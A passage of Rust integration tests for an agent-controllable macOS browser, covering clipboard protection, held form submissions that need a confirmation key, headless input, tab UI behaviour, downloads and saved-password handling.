    let p = a.ok("page.open", json!({"url": fx.url("/ticking")}))["page"].clone();
    let t = Instant::now();
    let read = a.ok("tree.read", json!({"page": p, "format": "text"}));
    let took = t.elapsed();
    assert!(took < Duration::from_millis(2200), "{took:?}");
    // Said, so the caller knows parts may still be coming.
    assert_eq!(read["still_changing"], true, "{read}");
    // `now`: as the page is, at once.
    let t = Instant::now();
    let read = a.ok(
        "tree.read",
        json!({"page": p, "format": "text", "now": true}),
    );
    assert!(
        t.elapsed() < Duration::from_millis(300),
        "{:?}",
        t.elapsed()
    );
    assert!(read.get("still_changing").is_none(), "{read}");
    let view = a.ok("tree.view", json!({"page": p, "now": true}));
    assert!(view.get("still_changing").is_none(), "{view}");
    app.quit();
}

/// IT-299: a page in an agent tab never writes the user's clipboard. A copy on the agent's click (the async Clipboard
/// API, `execCommand('copy')`, a ClipboardItem filled after a fetch) or a ⌘C the agent sends is undone once the
/// action settles: the user's contents are put back and the action says so (`effects.blocked_ui`). The test keeps the
/// tester's clipboard and puts it back at the end.
#[test]
#[ignore]
fn it299_agent_pages_never_write_the_users_clipboard() {
    use serde_json::json;
    // The test build's own clipboard stands for the Mac's (no test touches the user's).
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it299"}));
    let p = a.ok("page.open", json!({"url": fx.url("/copies")}))["page"].clone();
    let paste = |app: &mut App| -> String {
        app.call(Command::TestClipboardText { set: None })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let copy = |app: &mut App, t: &str| {
        app.call(Command::TestClipboardText {
            set: Some(t.into()),
        });
    };
    let mut failures = Vec::new();
    for (i, id) in ["#direct", "#exec", "#item"].iter().enumerate() {
        let mine = format!("the user's own text {i}");
        copy(&mut app, &mine);
        let r = a.ok("act.click", json!({"page": p, "target": {"selector": id}}));
        std::thread::sleep(Duration::from_millis(300));
        let now = paste(&mut app);
        if now != mine {
            failures.push(format!("{id}: clipboard is {now:?}"));
        }
        if !r["effects"]["blocked_ui"].to_string().contains("clipboard") {
            failures.push(format!("{id}: not said: {r}"));
        }
    }
    // A ⌘C the agent sends, with text selected on the page.
    copy(&mut app, "the user's own text keys");
    a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#words"}}),
    );
    a.ok("act.press", json!({"page": p, "key": "Meta+a"}));
    a.ok("act.press", json!({"page": p, "key": "Meta+c"}));
    std::thread::sleep(Duration::from_millis(300));
    let now = paste(&mut app);
    if now != "the user's own text keys" {
        failures.push(format!("Meta+c: clipboard is {now:?}"));
    }
    // Another app copies while an agent's action is under way (the user, in another browser): theirs stands, whether
    // the page copied too before it (`#copyslow`) or not (`#busy`). Another process writes the build's own clipboard.
    let elsewhere = |text: String| {
        std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(500));
            let js = format!(
                "ObjC.import('AppKit'); var b = $.NSPasteboard.pasteboardWithName('dev.purowser.test-clipboard'); \
                 b.clearContents; b.setStringForType({text:?}, $.NSPasteboardTypeString)"
            );
            std::process::Command::new("osascript")
                .args(["-l", "JavaScript", "-e", &js])
                .output()
                .unwrap();
        })
    };
    for (id, theirs) in [
        ("#busy", "copied elsewhere 1"),
        ("#copyslow", "copied elsewhere 2"),
    ] {
        copy(&mut app, "the user's own text before");
        let writer = elsewhere(theirs.to_string());
        let started = Instant::now();
        a.ok("act.click", json!({"page": p, "target": {"selector": id}}));
        let took = started.elapsed();
        writer.join().unwrap();
        std::thread::sleep(Duration::from_millis(300));
        let now = paste(&mut app);
        if took < Duration::from_millis(900) {
            failures.push(format!(
                "{id}: the action settled before the other app wrote ({took:?})"
            ));
        } else if now != theirs {
            failures.push(format!("{id}: another app's copy replaced by {now:?}"));
        }
    }
    app.quit();
    assert!(failures.is_empty(), "{failures:?}");
}

/// IT-300: a headless host takes an agent's input without ever coming forward: a trusted click, typed text with
/// Enter, a key, a picked option, a checkbox and a whole form, and the page shows each. The frontmost app stays the
/// one before the launch.
#[test]
#[ignore]
fn it300_headless_host_takes_input() {
    use serde_json::json;
    let front = || {
        let out = std::process::Command::new("lsappinfo")
            .arg("front")
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    };
    let fx = Fixtures::start();
    let before = front();
    let mut app = App::launch(&["--headless", &fx.url("/page?title=Host")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let sel = |css: &str| json!({"selector": css});
    // Typed text and Enter (trusted keys).
    let p = a.ok("page.open", json!({"url": fx.url("/keys")}))["page"].clone();
    a.ok(
        "act.type",
        json!({"page": p, "target": sel("#q"), "text": "headless"}),
    );
    a.ok("act.press", json!({"page": p, "key": "Enter"}));
    a.ok(
        "wait.text",
        json!({"page": p, "text": "submitted headless", "timeout_ms": 5000}),
    );
    // A click, a pick and a checkbox.
    let w = a.ok("page.open", json!({"url": fx.url("/widgets")}))["page"].clone();
    a.ok("act.click", json!({"page": w, "target": sel("#count")}));
    a.ok(
        "wait.text",
        json!({"page": w, "text": "Count 1", "timeout_ms": 5000}),
    );
    a.ok(
        "act.select",
        json!({"page": w, "target": sel("#color"), "label": "Green"}),
    );
    a.ok(
        "wait.text",
        json!({"page": w, "text": "color g", "timeout_ms": 5000}),
    );
    a.ok(
        "act.check",
        json!({"page": w, "target": sel("#agree"), "checked": true}),
    );
    a.ok(
        "wait.text",
        json!({"page": w, "text": "agree true", "timeout_ms": 5000}),
    );
    // A whole form, the city list that appears after the country included.
    let f = a.ok("page.open", json!({"url": fx.url("/apply")}))["page"].clone();
    a.ok(
        "act.fill_form",
        json!({"page": f, "fields": [
            {"target": sel("[name=name]"), "text": "Alex Doe"},
            {"target": sel("[name=country]"), "label": "Germany"},
            {"target": sel("[name=city]"), "label": "Berlin"},
            {"target": sel("[name=terms]"), "checked": true},
        ]}),
    );
    let tree = a.ok("tree.view", json!({"page": f}));
    assert_eq!(node(&tree, "textbox", "Full name")["value"], "Alex Doe");
    assert_eq!(node(&tree, "combobox", "City")["value"], "Berlin");
    assert_eq!(front(), before, "a headless host never takes the front");
    app.quit();
}

/// IT-301: a click on a button that sends, posts, buys or deletes is held by the host for every client (a script
/// included), with what would go out and a key; the key for those contents lets it go, a key from before the form
/// changed doesn't.
#[test]
#[ignore]
fn it301_sends_are_held_in_the_host() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--headless", &fx.url("/page?title=Host")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let p = a.ok("page.open", json!({"url": fx.url("/apply")}))["page"].clone();
    a.ok(
        "act.fill",
        json!({"page": p, "target": {"selector": "[name=name]"}, "value": "Alex Doe"}),
    );
    let send = node(
        &a.ok("tree.view", json!({"page": p})),
        "button",
        "Send application",
    )["ref"]
        .clone();
    let click = json!({"page": p, "target": {"ref": send}});
    assert_eq!(
        a.call_raw("act.click", click.clone()),
        Err("needs_confirmation".into())
    );
    let held = a.last_error.clone();
    assert!(
        held["data"]["preview"]
            .as_str()
            .unwrap()
            .contains("Alex Doe"),
        "{held}"
    );
    let key = held["data"]["confirm"].clone();
    // The form changed after the look: the old key no longer lets it go.
    a.ok(
        "act.fill",
        json!({"page": p, "target": {"selector": "[name=name]"}, "value": "Someone Else"}),
    );
    let mut stale = click.clone();
    stale["confirm"] = key;
    assert_eq!(
        a.call_raw("act.click", stale),
        Err("needs_confirmation".into())
    );
    // A script is held the same way.
    let r = a.call_raw(
        "script.run",
        json!({"source": "try { await browser.call('act.click', args); result('went'); } catch (e) { result(e.kind); }",
               "args": click}),
    );
    assert_eq!(r.unwrap()["result"], "needs_confirmation");
    // With the key for what's there now, it goes.
    let mut ok = click.clone();
    ok["confirm"] = a.last_error["data"]["confirm"].clone();
    let _ = a.call_raw("act.click", click.clone());
    ok["confirm"] = a.last_error["data"]["confirm"].clone();
    assert!(a.call_raw("act.click", ok).is_ok(), "{}", a.last_error);
    // Enter in a field of that form, and a double click on its button, are held the same way.
    let p = a.ok("page.open", json!({"url": fx.url("/apply")}))["page"].clone();
    a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "[name=name]"}}),
    );
    let enter = json!({"page": p, "key": "Enter"});
    assert_eq!(
        a.call_raw("act.press", enter.clone()),
        Err("needs_confirmation".into())
    );
    let mut confirmed = enter.clone();
    confirmed["confirm"] = a.last_error["data"]["confirm"].clone();
    assert!(
        a.call_raw("act.press", confirmed).is_ok(),
        "{}",
        a.last_error
    );
    // Other keys, and Enter outside such a form, aren't held.
    assert!(
        a.call_raw("act.press", json!({"page": p, "key": "Tab"}))
            .is_ok()
    );
    let send = node(
        &a.ok("tree.view", json!({"page": p})),
        "button",
        "Send application",
    )["ref"]
        .clone();
    assert_eq!(
        a.call_raw("act.dblclick", json!({"page": p, "target": {"ref": send}})),
        Err("needs_confirmation".into())
    );
    // By what the form does, whatever its button says: a form that posts is held; a sign-in that posts and a
    // search that gets aren't.
    let p = a.ok("page.open", json!({"url": fx.url("/forms-by-method")}))["page"].clone();
    let sel = |css: &str| json!({"page": p, "target": {"selector": css}});
    assert_eq!(
        a.call_raw("act.click", sel("#pay button")),
        Err("needs_confirmation".into())
    );
    assert!(
        a.last_error["data"]["preview"]
            .as_str()
            .unwrap()
            .contains("Amount"),
        "{}",
        a.last_error
    );
    a.ok("act.click", sel("#find input"));
    a.ok("act.type", json!({"page": p, "text": "x"}));
    assert!(
        a.call_raw("act.press", json!({"page": p, "key": "Enter"}))
            .is_ok(),
        "{}",
        a.last_error
    );
    let p = a.ok("page.open", json!({"url": fx.url("/forms-by-method")}))["page"].clone();
    let sel = |css: &str| json!({"page": p, "target": {"selector": css}});
    assert!(
        a.call_raw("act.click", sel("#login button")).is_ok(),
        "{}",
        a.last_error
    );
    app.quit();
}

/// IT-302: a loading class left on content that already arrived (a table wrapper still named `datatable-loading`, a
/// tab link named `loading`) doesn't hold the load: the page is ready at once, not after the wait for a stale marker.
#[test]
#[ignore]
fn it302_loading_classes_on_arrived_content_dont_hold_a_load() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--headless", &fx.url("/page?title=Host")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let opened = a.ok("page.open", json!({"url": fx.url("/ready/stale-marker")}));
    assert_eq!(opened["readiness"]["ready"], true, "{opened}");
    let ms = opened["readiness"]["ms"].as_u64().unwrap();
    assert!(
        ms < 1000,
        "waited {ms} ms on a page that came with its content: {opened}"
    );
    app.quit();
}

/// IT-303: a script's mistakes say what to do, and what it threw stays out of the journal: a target that is a
/// Promise (an un-awaited `find`) asks for `await`; a page id that isn't open points at `page.list`; the journal's
/// `script.failed` keeps the length of the script's own message, not its words.
#[test]
#[ignore]
fn it303_script_errors_say_what_to_do() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--headless", &fx.url("/page?title=Host")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1"}));
    let p = a.ok("page.open", json!({"url": fx.url("/agent")}))["page"].clone();
    let run = |a: &mut Agent, source: &str| {
        let r = a.call("script.run", json!({"source": source, "args": {"page": p}}));
        assert_eq!(r, Err("script_failed".into()));
        a.last_error["message"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let m = run(
        &mut a,
        "const page = browser.page(args.page); const b = page.find('button', 'Send'); await page.click(b);",
    );
    assert!(m.contains("await it first"), "{m}");
    let m = run(&mut a, "await browser.page('p9.9').click('#send');");
    assert!(m.contains("page.list"), "{m}");
    run(&mut a, "throw new Error('the secret code is 424242');");
    // Refs as the views show them, and a read with find words.
    let send = node(&a.ok("tree.view", json!({"page": p})), "button", "Send")["ref"].clone();
    let r = a.ok(
        "script.run",
        json!({"source": format!("const page = browser.page(args.page); await page.type('#email', 'a@b.example'); const go = async (t) => {{ try {{ await page.click(t); }} catch (e) {{ if (e.kind !== 'needs_confirmation') throw e; await page.click(t, {{confirm: e.data.confirm}}); }} }}; await go('[{send}]'); await go('[ref=\"{send}\"]'); result(await page.read({{find: 'sent'}}));"), "args": {"page": p}}),
    );
    assert!(
        r["result"].as_str().unwrap().contains("sent a@b.example"),
        "{r}"
    );
    // A find in a table keeps each matching row whole: the row numbered 180 with its own figures.
    let t = a.ok("page.open", json!({"url": fx.url("/rows")}))["page"].clone();
    let r = a.ok(
        "script.run",
        json!({"source": "result(await browser.page(args.page).read({find: '180'}));", "args": {"page": t}}),
    );
    let text = r["result"].as_str().unwrap();
    assert!(
        text.lines()
            .any(|l| l.contains("180") && l.contains("Beta") && l.contains("-1,442")),
        "{text}"
    );
    // A node found before a pick that reloaded the page still works (found again by its role and name).
    let k = a.ok("page.open", json!({"url": fx.url("/reload-pick")}))["page"].clone();
    let r = a.ok(
        "script.run",
        json!({"source": "const p = browser.page(args.page); const y = await p.find('combobox', 'Year'); const k = await p.find('combobox', 'Kind'); await p.select(y, '2027'); await p.waitForSelector('#year'); await p.select(k, 'All'); result(await p.read());", "args": {"page": k}}),
    );
    assert!(
        r["result"].as_str().unwrap().contains("year 2027 kind All"),
        "{r}"
    );
    // No timers in scripts: the error says how to wait instead.
    let m = run(&mut a, "await new Promise(r => setTimeout(r, 10));");
    assert!(m.contains("waitFor"), "{m}");
    let j = a.ok("journal.query", json!({"kind": "script.failed"}));
    let text = j.to_string();
    assert!(!text.contains("424242"), "{text}");
    assert!(text.contains("redacted"), "{text}");
    app.quit();
}

/// IT-304: page churn doesn't lay the tab strip out (plan). A title, loading or favicon change redraws that tab
/// alone, for the user's tabs and agents' alike; tabs opened, closed or selected move the others. None of it starts a
/// fade (only the user's pointer does). Also logs the chrome views holding a drawn backing store.
#[test]
#[ignore]
fn it304_page_churn_doesnt_lay_out_the_strip() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_TEST_MOTION", "1")],
    );
    app.wait(None, "finished", 0);
    let layouts = |app: &mut App| app.state()["windows"][0]["strip_layouts"].as_u64().unwrap();
    let fades = |app: &mut App| app.state()["fades"].as_u64().unwrap();
    let fades_before = fades(&mut app);
    let stores = app.call(Command::BackingStores);
    eprintln!("IT-304 backing stores: {stores}");

    // The user's page changes its title: one tab redraws, the strip stays.
    let before = layouts(&mut app);
    app.eval("document.title = 'Renamed'");
    app.until("renamed", |s| {
        s["windows"][0]["tabs"][0]["title"] == "Renamed"
    });
    assert_eq!(
        layouts(&mut app),
        before,
        "a title change laid the strip out"
    );

    // An agent's tab: opening it moves the others; its loads and titles don't.
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = agent.ok("page.open", json!({"url": fx.url("/page?title=A0")}))["page"].clone();
    app.until("agent tab", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .is_some_and(|t| t.len() == 2)
    });
    let opened = layouts(&mut app);
    assert!(opened > before, "opening a tab must lay the strip out");
    for i in 1..=5 {
        agent.ok(
            "page.navigate",
            json!({"page": p, "url": fx.url(&format!("/page?title=A{i}"))}),
        );
    }
    app.until("agent title", |s| {
        s["windows"][0]["tabs"].as_array().is_some_and(|t| {
            t.iter()
                .any(|t| t["title"] == "A5" && t["loading"] == false)
        })
    });
    assert_eq!(
        layouts(&mut app),
        opened,
        "an agent's loads and titles laid the strip out"
    );
    agent.ok("page.close", json!({"page": p}));
    app.until("agent tab closed", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .is_some_and(|t| t.len() == 1)
    });
    assert!(
        layouts(&mut app) > opened,
        "closing a tab must lay the strip out"
    );

    // Nothing the agent did, nor the page's own changes, started a fade; the user's pointer does.
    assert_eq!(fades(&mut app), fades_before, "agent changes never animate");
    let tab = app.state()["windows"][0]["tabs"][0]["id"].as_u64().unwrap();
    app.call(Command::TabHover { tab: Some(tab) });
    app.until("a fade for the pointer", |s| {
        s["fades"].as_u64().unwrap() > fades_before
    });
    app.quit();
}

/// IT-305: the site and notes panels each reuse one popover. macOS keeps about 1.6 MB for every popover after it
/// closes, so a new one per opening grew the app by 2 to 2.5 MB each time (61 openings of the site panel: 37 → 151 MB).
#[test]
#[ignore]
fn it305_panels_reuse_their_popover() {
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let ids = |app: &mut App| app.state()["popovers"].clone();
    assert!(
        ids(&mut app)["site"].is_null(),
        "no popover before the first opening"
    );
    app.call(Command::SitePanel { press: None });
    let site = ids(&mut app)["site"].clone();
    assert!(site.is_u64(), "{site}");
    for _ in 0..3 {
        app.call(Command::SitePanel { press: None });
    }
    assert_eq!(ids(&mut app)["site"], site);

    for round in 0..3 {
        app.call(Command::Click {
            control: "notes".into(),
        });
        app.until("notes open", |s| s["windows"][0]["notes_open"] == true);
        app.call(Command::Click {
            control: "notes".into(),
        });
        app.until("notes closed", |s| s["windows"][0]["notes_open"] == false);
        let notes = ids(&mut app)["notes"].clone();
        assert!(notes.is_u64(), "{notes}");
        if round == 0 {
            assert_ne!(notes, site, "each panel has its own");
        }
    }
    let first = ids(&mut app)["notes"].clone();
    app.call(Command::Click {
        control: "notes".into(),
    });
    app.until("notes open again", |s| {
        s["windows"][0]["notes_open"] == true
    });
    assert_eq!(ids(&mut app)["notes"], first);
    app.quit();
}

/// IT-306: the hover card. After the pointer rests on a tab, a card under it gives the page's title, its site and its
/// memory. Moving to another tab while it shows updates it at once, and leaving hides it.
#[test]
#[ignore]
fn it306_tab_hover_card() {
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=First")]);
    app.wait(None, "finished", 0);
    let second = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Second")),
        owner: None,
        background: Some(true),
    })["tab"]
        .as_u64()
        .unwrap();
    app.wait(Some(second), "finished", 0);
    let first = app.state()["windows"][0]["tabs"][0]["id"].as_u64().unwrap();
    assert!(app.state()["tab_card"].is_null());

    app.call(Command::TabHover { tab: Some(first) });
    let st = app.until("the card", |s| !s["tab_card"].is_null());
    let card = st["tab_card"].as_array().unwrap().clone();
    assert_eq!(card[0], "First", "{card:?}");
    assert!(
        card[1].as_str().unwrap().starts_with("127.0.0.1:"),
        "{card:?}"
    );
    assert!(card[2].as_str().unwrap().ends_with("MB memory"), "{card:?}");

    // Onto the next tab: the card follows without the rest.
    app.call(Command::TabHover { tab: Some(second) });
    app.until("the second tab's card", |s| s["tab_card"][0] == "Second");

    // A new tab has nothing to tell: no card, and the one showing goes.
    let blank = app.call(Command::OpenTab {
        url: None,
        owner: None,
        background: Some(true),
    })["tab"]
        .as_u64()
        .unwrap();
    app.call(Command::TabHover { tab: Some(blank) });
    app.until("no card on a new tab", |s| s["tab_card"].is_null());
    std::thread::sleep(std::time::Duration::from_millis(700));
    assert!(
        app.state()["tab_card"].is_null(),
        "still none after the rest delay"
    );

    // A page still loading has no title yet: its card (and its tab) give its address, short, not "New Tab".
    let slow = app.call(Command::OpenTab {
        url: Some(fx.url("/slow?ms=4000")),
        owner: None,
        background: Some(true),
    })["tab"]
        .as_u64()
        .unwrap();
    app.call(Command::TabHover { tab: Some(slow) });
    let st = app.until("the loading tab's card", |s| !s["tab_card"].is_null());
    let label = st["tab_card"][0].as_str().unwrap().to_string();
    assert!(
        label.starts_with("127.0.0.1:") && label.ends_with("/slow?ms=4000"),
        "{label}"
    );

    // The tab under the card closes: the card goes with it, not at the next new tab.
    app.call(Command::TabHover { tab: Some(second) });
    app.until("the second tab's card again", |s| {
        s["tab_card"][0] == "Second"
    });
    app.call(Command::CloseTab { tab: second });
    app.until("no card once its tab closed", |s| s["tab_card"].is_null());

    app.call(Command::TabHover { tab: None });
    app.until("no card", |s| s["tab_card"].is_null());
    app.quit();
}

/// IT-307: the downloads panel. A download from the user's tab shows in it with its progress while it runs. Cancel
/// stops it and removes the partial file. The panel's refresh timer runs only while it shows and something downloads.
#[test]
#[ignore]
fn it307_downloads_panel() {
    let fx = Fixtures::start();
    let downloads = tempfile::tempdir().unwrap();
    let mut app = launch_with_page(&fx, "Start");
    // The panel's state is its own command (reading it samples the downloads).
    let panel = |app: &mut App| {
        app.call(Command::DownloadsPanel {
            action: "state".into(),
        })
    };
    let wait = |app: &mut App, what: &str, check: &dyn Fn(&serde_json::Value) -> bool| {
        let start = std::time::Instant::now();
        loop {
            let p = panel(app);
            if check(&p) {
                return p;
            }
            assert!(
                start.elapsed() < std::time::Duration::from_secs(10),
                "timed out waiting for {what}: {p}"
            );
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
    };
    app.call(policy(
        false,
        None,
        vec![],
        Some(downloads.path().to_string_lossy().into_owned()),
    ));
    // The downloads button (and so the panel) appears with the first download.
    app.call(Command::Navigate {
        text: fx.url("/slow-download?size=4194304&ms=100"),
    });
    app.until("the downloads button", |s| {
        s["windows"][0]["downloads_indicator"] == true
    });
    assert_eq!(panel(&mut app)["timer"], false, "closed: no timer");
    app.call(Command::DownloadsPanel {
        action: "open".into(),
    });
    wait(&mut app, "panel open", &|p| p["open"] == true);
    let st = wait(&mut app, "a running row with its progress", &|p| {
        let row = &p["rows"][0];
        row["state"] == "running" && row["status"].as_str().is_some_and(|t| t.contains(" of "))
    });
    assert_eq!(st["rows"][0]["name"], "slow.bin");
    assert_eq!(st["timer"], true);
    let path = st["rows"][0]["path"].as_str().unwrap().to_string();

    app.call(Command::DownloadsPanel {
        action: "cancel:0".into(),
    });
    wait(&mut app, "cancelled", &|p| {
        p["rows"][0]["state"] == "cancelled"
    });
    wait(&mut app, "timer stopped", &|p| p["timer"] == false);
    let start = std::time::Instant::now();
    while std::path::Path::new(&path).exists() {
        assert!(
            start.elapsed() < std::time::Duration::from_secs(5),
            "the partial file stays: {path}"
        );
        std::thread::sleep(std::time::Duration::from_millis(50));
    }

    app.call(Command::DownloadsPanel {
        action: "close".into(),
    });
    wait(&mut app, "panel closed", &|p| {
        p["open"] == false && p["timer"] == false
    });
    app.quit();
}

/// IT-308: a reload, back or forward the user asks for puts the page's URL back in the address field, even after
/// they cleared it or typed something else into it.
#[test]
#[ignore]
fn it308_address_field_follows_reload_and_history() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "One");
    let one = fx.url("/page?title=One");
    let two = fx.url("/page?title=Two");
    app.call(Command::Navigate { text: two.clone() });
    app.until("second page", |s| {
        s["windows"][0]["tabs"][0]["title"] == "Two"
    });

    // Cleared, then reloaded.
    app.call(Command::TypeAddress { text: "".into() });
    app.until("cleared", |s| s["windows"][0]["address"] == "");
    app.call(Command::Reload);
    app.until("the URL after a reload", |s| {
        s["windows"][0]["address"] == two.as_str()
    });

    // Something else typed, then back.
    app.call(Command::TypeAddress {
        text: "half typed".into(),
    });
    app.until("typed", |s| s["windows"][0]["address"] == "half typed");
    app.call(Command::Back);
    app.until("the URL after back", |s| {
        s["windows"][0]["address"] == one.as_str()
    });

    // Cleared, then forward.
    app.call(Command::TypeAddress { text: "".into() });
    app.call(Command::Forward);
    app.until("the URL after forward", |s| {
        s["windows"][0]["address"] == two.as_str()
    });
    app.quit();
}

/// IT-330: the user's saved passwords.
/// - Signing in on a user's tab offers to save the password: only for the user's own click, never for a script's.
/// - Saved, it fills from the menu at a pressed sign-in field. Signing in with it again offers nothing. Another
///   password offers Update, and Never for This Site stops the offers.
/// - The passwords window shows a password only after authentication, and deletes.
/// - Agents: nothing while sharing is off. When it is on, nothing before the user's grant, and with the grant the
///   browser types it and no answer holds it. A headless host started with `--share-passwords-with-agents` uses
///   the user's store; one without the flag doesn't.
#[test]
#[ignore]
fn it330_saved_passwords() {
    use serde_json::json;
    let fx = Fixtures::start();
    let login = fx.url("/login");
    let mut app = App::launch(&["--control", &login]);
    app.wait(None, "finished", 0);
    let secret = "PW_CANARY_signin_31";
    let center = |app: &mut App, id: &str| -> (f64, f64) {
        let at = app.eval(&format!(
            "(() => {{ const r = document.getElementById('{id}').getBoundingClientRect(); \
             return (r.left + r.width / 2) + ',' + (r.top + r.height / 2); }})()"
        ));
        let (x, y) = at.split_once(',').expect("a point");
        (x.parse().unwrap(), y.parse().unwrap())
    };
    let fill_in = |app: &mut App, user: &str, pass: &str| {
        app.eval(&format!(
            "document.getElementById('u').value = '{user}'; document.getElementById('pw').value = '{pass}'; 1"
        ));
    };
    let state = |app: &mut App| {
        app.call(Command::Passwords {
            action: "state".into(),
        })
    };
    let bar = |app: &mut App| state(app)["bar"].as_str().map(str::to_string);
    // The window turns key first (an inactive window's first click only activates it): Escape does nothing here.
    app.call(Command::Key {
        key: "\u{1b}".into(),
        modifiers: String::new(),
        key_code: Some(53),
    });

    // A script's click is no sign-in by the user: no offer.
    fill_in(&mut app, "ann", secret);
    app.eval("document.getElementById('go').click(); 1");
    std::thread::sleep(Duration::from_millis(400));
    assert_eq!(bar(&mut app), None, "a script's click offers nothing");
    // Nor the user's click on a "show password" button (`type=button`) beside the field.
    let (ex, ey) = center(&mut app, "eye");
    app.call(Command::AppClick { x: ex, y: ey });
    std::thread::sleep(Duration::from_millis(400));
    assert_eq!(
        bar(&mut app),
        None,
        "the show-password button offers nothing"
    );
    app.eval("document.getElementById('pw').type = 'password'; 1");
    // The user's click: the offer.
    let (gx, gy) = center(&mut app, "go");
    app.call(Command::AppClick { x: gx, y: gy });
    let mut offered = None;
    for _ in 0..40 {
        offered = bar(&mut app);
        if offered.is_some() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(
        offered.as_deref(),
        Some("Save the password for ann on 127.0.0.1?")
    );
    app.call(Command::Passwords {
        action: "save".into(),
    });
    assert_eq!(bar(&mut app), None);
    // Sealed off the main thread (the key may need macOS's question), then written.
    let profile = app.profile().to_path_buf();
    let mut index = String::new();
    for _ in 0..50 {
        index = std::fs::read_to_string(profile.join("passwords.json")).unwrap_or_default();
        if index.contains("sealed") {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(
        app.call(Command::Passwords {
            action: "list".into()
        }),
        json!([{"site": "127.0.0.1", "username": "ann"}])
    );
    assert!(
        index.contains("\"sealed\""),
        "the password is sealed in its record"
    );
    assert!(!index.contains(secret), "never in plain text");
    // One key for the profile, named in secret-key.json (the test stand-in keeps it in the profile, not the Keychain).
    let key_file = std::fs::read_to_string(profile.join("secret-key.json")).expect("the key file");
    let id = serde_json::from_str::<Value>(&key_file).unwrap()["id"]
        .as_str()
        .unwrap()
        .to_string();
    let key = std::fs::read(profile.join("test-keys").join(&id)).expect("the key, by its id");
    assert_eq!(key.len(), 32);
    assert_eq!(
        std::fs::read_dir(profile.join("test-keys"))
            .unwrap()
            .count(),
        1
    );

    // Filled from the menu at the pressed field (the test chooses from what it offers).
    let since = app.seq();
    app.call(Command::Click {
        control: "reload".into(),
    });
    app.wait(None, "finished", since);
    let (ux, uy) = center(&mut app, "u");
    app.call(Command::AppClick { x: ux, y: uy });
    let mut offer = Value::Null;
    for _ in 0..40 {
        offer = state(&mut app)["fill"].clone();
        if !offer.is_null() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(offer, json!(["ann"]));
    assert_eq!(
        app.call(Command::Passwords {
            action: "fill:ann".into()
        }),
        json!(true)
    );
    app.until_eval(
        None,
        &format!(
            "document.getElementById('u').value === 'ann' && document.getElementById('pw').value === '{secret}'"
        ),
        "the form filled",
    );
    let (gx, gy) = center(&mut app, "go");
    app.call(Command::AppClick { x: gx, y: gy });
    app.until_eval(
        None,
        "document.getElementById('out').textContent === 'Signed in as ann'",
        "signed in",
    );
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(bar(&mut app), None, "the saved password offers nothing");
    // Another password: Update (not now).
    fill_in(&mut app, "ann", "PW_other_1");
    app.call(Command::AppClick { x: gx, y: gy });
    // Offered once the saved one is read (off the main thread) and found different.
    let mut offered = None;
    for _ in 0..50 {
        offered = bar(&mut app);
        if offered.is_some() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(
        offered.as_deref(),
        Some("Update the saved password for ann on 127.0.0.1?")
    );
    app.call(Command::Passwords {
        action: "later".into(),
    });
    // Never for this site: no offer for anyone after.
    fill_in(&mut app, "bob", "PW_bob_1");
    app.call(Command::AppClick { x: gx, y: gy });
    let mut offered = None;
    for _ in 0..50 {
        offered = bar(&mut app);
        if offered.as_deref().is_some_and(|b| b.contains("bob")) {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert!(offered.is_some_and(|b| b.contains("bob")));
    app.call(Command::Passwords {
        action: "never".into(),
    });
    fill_in(&mut app, "carl", "PW_carl_1");
    app.call(Command::AppClick { x: gx, y: gy });
    std::thread::sleep(Duration::from_millis(400));
    assert_eq!(bar(&mut app), None, "never for this site");

    // Agents: nothing while sharing is off.
    let profile = app.profile().to_path_buf();
    let mut a = Agent::connect(&profile);
    a.ok("hello", json!({"protocol": "0.1", "token": "signer"}));
    assert_eq!(a.ok("credential.list", json!({}))["credentials"], json!([]));
    let p = a.ok("page.open", json!({"url": login}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": p}));
    let (user, pass, go) = (
        node(&tree, "textbox", "Username")["ref"].clone(),
        node(&tree, "textbox", "Password")["ref"].clone(),
        node(&tree, "button", "Sign in")["ref"].clone(),
    );
    let off = a.call(
        "act.fill_credential",
        json!({"page": p, "target": {"ref": pass}, "field": "password"}),
    );
    assert!(off.is_err(), "sharing off: {off:?}");
